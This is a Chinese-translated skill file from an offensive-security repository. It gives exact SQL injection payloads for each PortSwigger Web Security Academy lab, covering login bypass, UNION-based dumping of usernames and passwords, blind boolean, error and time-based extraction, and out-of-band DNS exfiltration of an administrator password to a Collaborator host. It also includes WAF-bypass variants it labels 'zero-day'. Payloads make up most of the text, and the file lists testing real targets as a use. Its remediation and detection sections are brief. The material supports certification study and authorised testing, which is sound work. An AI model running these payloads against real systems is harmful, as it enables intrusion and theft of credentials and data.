---
name: SQL Injection — Complete Deep Dive
title: SQL 注入 — 完整深度剖析
description: 完整的 PortSwigger 深度剖析，包含每个实验变体的精确 Payload，包括零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/sql-injection/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# SQL 注入 — 完整深度剖析

> **深度剖析实验手册** — 每个 PortSwigger 实验变体，配精确 Payload、
> 绕过技术与零日扩展。难度：🟢 Apprentice 🟡 Practitioner 🔴 Expert

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对这些漏洞类别测试真实目标
- 漏洞赏金狩猎 — 这些确切的技术能发现真实漏洞
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（Community 版对大多数场景可用）
- 配置了代理的浏览器
- 用于 OOB 测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准实验 Payload。
### 阶段 3：零日升级
- 对过滤器做模糊测试、绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：WHERE 子句隐藏数据 🟢 APPRENTICE

```http
GET /filter?category=Gifts'+OR+1=1-- HTTP/1.1
```
**为什么会成功：** `--` 注释掉 WHERE 子句的其余部分（`AND released=1`），从而暴露未发布的产品。
**零日变体：** 尝试 `category=Gifts'/**/OR/**/1=1--`，利用 SQL 注释作为空白字符实现 WAF 绕过。
---

### 实验 2：登录绕过 🟢 APPRENTICE

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=administrator'--&password=anything
```
**为什么会成功：** `administrator` 之后的 `'--` 注释掉了 SQL 查询中的密码校验。
**零日：** 尝试 `username=admin'/*&password=*/OR/**/1=1--` — 多行注释包裹。
---

### 实验 3：Oracle 上的数据库类型/版本 🟡 PRACTITIONER

```http
GET /filter?category=Gifts'+UNION+SELECT+banner,NULL+FROM+v$version-- HTTP/1.1
```
**步骤 1：** 确定列数：`'+ORDER+BY+2--`（如果 2 正常但 3 报错 = 2 列）
**步骤 2：** Oracle 需要 FROM：`'+UNION+SELECT+NULL,NULL+FROM+dual--`
**步骤 3：** 提取：`'+UNION+SELECT+banner,NULL+FROM+v$version--`
---

### 实验 4：MySQL/Microsoft 上的数据库类型/版本 🟡 PRACTITIONER

```http
GET /filter?category=Gifts'+UNION+SELECT+@@version,NULL--+- HTTP/1.1
```
**MySQL 注意：** 注释需要 `-- -`（空格加短横线）或 `#`（URL 编码为 `%23`）。
**Microsoft：** `'+UNION+SELECT+@@version,NULL--`
---

### 实验 5：列举非 Oracle 环境的内容 🟡 PRACTITIONER

```http
# Step 1: Get table names
'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables--

# Step 2: Get columns from users table
'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_abcdef'--

# Step 3: Extract credentials
'+UNION+SELECT+username_abcdef,password_abcdef+FROM+users_abcdef--
```
---

### 实验 6：列举 Oracle 环境的内容 🟡 PRACTITIONER

```http
# Step 1: Get tables
'+UNION+SELECT+table_name,NULL+FROM+all_tables--

# Step 2: Get columns
'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_ABCDEF'--

# Step 3: Extract
'+UNION+SELECT+USERNAME_ABCDEF,PASSWORD_ABCDEF+FROM+USERS_ABCDEF--
```
---

### 实验 7：UNION 确定列数 🟡 PRACTITIONER

```http
# Method 1: ORDER BY (increment until error)
'+ORDER+BY+1--    -> OK
'+ORDER+BY+2--    -> OK  
'+ORDER+BY+3--    -> OK
'+ORDER+BY+4--    -> ERROR  => 3 columns

# Method 2: UNION NULL (add NULLs until match)
'+UNION+SELECT+NULL--         -> ERROR
'+UNION+SELECT+NULL,NULL--    -> ERROR
'+UNION+SELECT+NULL,NULL,NULL-- -> OK => 3 columns
```
---

### 实验 8：UNION 寻找文本列 🟡 PRACTITIONER

```http
# After knowing 3 columns, test each for string:
'+UNION+SELECT+'abc',NULL,NULL--   -> ERROR (column 1 is not string)
'+UNION+SELECT+NULL,'abc',NULL--   -> OK! (column 2 accepts text)
'+UNION+SELECT+NULL,NULL,'abc'--   -> (test column 3 too)

# Now inject the required string:
'+UNION+SELECT+NULL,'TARGET_STRING',NULL--
```
---

### 实验 9：UNION 从其他表检索 🟡 PRACTITIONER

```http
'+UNION+SELECT+username,password+FROM+users--
```
使用输出中的 `administrator` 凭据登录。
---

### 实验 10：UNION 在单列中拼接多个值 🟡 PRACTITIONER

```http
# Only 1 string column? Concatenate!
# Oracle:    username||'~'||password
# MySQL:     CONCAT(username,'~',password)
# Postgres:  username||'~'||password
# MSSQL:     username+'~'+password

'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```
解析输出：`administrator~s3cr3tpassw0rd`
---

### 实验 11：盲注条件响应 🟡 PRACTITIONER

```http
# Confirm table exists:
Cookie: TrackingId=xyz'+AND+(SELECT+'a'+FROM+users+LIMIT+1)='a

# Confirm administrator exists:
Cookie: TrackingId=xyz'+AND+(SELECT+'a'+FROM+users+WHERE+username='administrator')='a

# Extract password length:
Cookie: TrackingId=xyz'+AND+(SELECT+'a'+FROM+users+WHERE+username='administrator'+AND+LENGTH(password)>19)='a

# Extract password char by char:
Cookie: TrackingId=xyz'+AND+(SELECT+SUBSTRING(password,1,1)+FROM+users+WHERE+username='administrator')='a
# Automate with Burp Intruder: position=1-20, charset=a-z0-9
```
---

### 实验 12：盲注条件错误 🟡 PRACTITIONER

```http
# Oracle error-based blind:
Cookie: TrackingId=xyz'||(SELECT+CASE+WHEN+(1=1)+THEN+TO_CHAR(1/0)+ELSE+''+END+FROM+dual)||'

# If TRUE: error (divide by zero). If FALSE: no error.

# Extract password:
Cookie: TrackingId=xyz'||(SELECT+CASE+WHEN+(SUBSTR(password,1,1)='a')+THEN+TO_CHAR(1/0)+ELSE+''+END+FROM+users+WHERE+username='administrator')||'
```
---

### 实验 13：可见错误型 SQLi 🟡 PRACTITIONER

```http
# Force error that leaks data:
Cookie: TrackingId=xyz'+AND+1=CAST((SELECT+password+FROM+users+LIMIT+1)+AS+int)--

# Error message will contain: "invalid input syntax for integer: 's3cr3tpassw0rd'"
# The password is leaked IN the error message itself!
```
---

### 实验 14：盲注时间延迟 🟡 PRACTITIONER

```http
# PostgreSQL: Cookie: TrackingId=xyz'||pg_sleep(10)--
# MySQL:      Cookie: TrackingId=xyz'+AND+SLEEP(10)--
# Oracle:     Cookie: TrackingId=xyz'||dbms_pipe.receive_message(('a'),10)--
# MSSQL:      Cookie: TrackingId=xyz';WAITFOR+DELAY+'0:0:10'--

# If response takes 10 seconds = vulnerable
```
---

### 实验 15：盲注时间延迟 + 数据提取 🟡 PRACTITIONER

```http
# PostgreSQL conditional time delay:
Cookie: TrackingId=xyz'%3BSELECT+CASE+WHEN+(SUBSTRING(password,1,1)='a')+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users+WHERE+username='administrator'--

# If response takes 5s = char is 'a'. Else instant response.
# Automate: Burp Intruder with Cluster Bomb, monitor response time.
```
---

### 实验 16：盲注带外交互 🟡 PRACTITIONER

```http
# Oracle XXE via SQLi (triggers DNS lookup):
Cookie: TrackingId=xyz'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3Fxml+version%3D"1.0"+encoding%3D"UTF-8"%3F><!DOCTYPE+root+[<!ENTITY+%25+remote+SYSTEM+"http://BURP-COLLABORATOR.net/">%25remote%3B]>'),'/l')+FROM+dual--

# Check Burp Collaborator for DNS/HTTP interaction
```
---

### 实验 17：盲注 OOB 数据外泄 🟡 PRACTITIONER

```http
# Oracle — exfiltrate password via DNS subdomain:
Cookie: TrackingId=xyz'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3Fxml+version%3D"1.0"+encoding%3D"UTF-8"%3F><!DOCTYPE+root+[<!ENTITY+%25+remote+SYSTEM+"http://'||(SELECT+password+FROM+users+WHERE+username%3D'administrator')||'.BURP-COLLAB.net/">%25remote%3B]>'),'/l')+FROM+dual--

# DNS query received: s3cr3tpassw0rd.BURP-COLLAB.net
```
---

### 实验 18：通过 XML 编码绕过过滤器 🔴 EXPERT

```http
POST /product/stock HTTP/1.1
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>1</productId>
  <storeId>&#x53;ELECT * FROM information_schema.tables</storeId>
</stockCheck>
```
**技术：** XML 十六进制实体（`&#x53;` = `S`）可绕过 WAF 的关键字检测。
**零日：** 与 `&#x55;NION &#x53;ELECT` 组合，在 XML 上下文中实现完整 UNION。
**扩展：** Hackvertor Burp 扩展可自动编码 Payload。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建可掩盖通用攻击模式的 WAF 规则。

## 零日研究方法论
当标准技术不奏效时：
1. **识别过滤器**：哪些字符/模式被阻断？
2. **研究绕过方式**：在 GitHub、Twitter、PortSwigger Research 上搜索新技术
3. **大量模糊测试**：使用带自定义字符集/标签列表的 Burp Intruder
4. **串联漏洞**：把两个中危发现组合成一个严重发现
5. **检查编码层次**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基于简单字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入校验：** 对所有输入进行净化并严格类型检查。
- **最小权限：** 约束组件执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger All Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/sql-injection/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
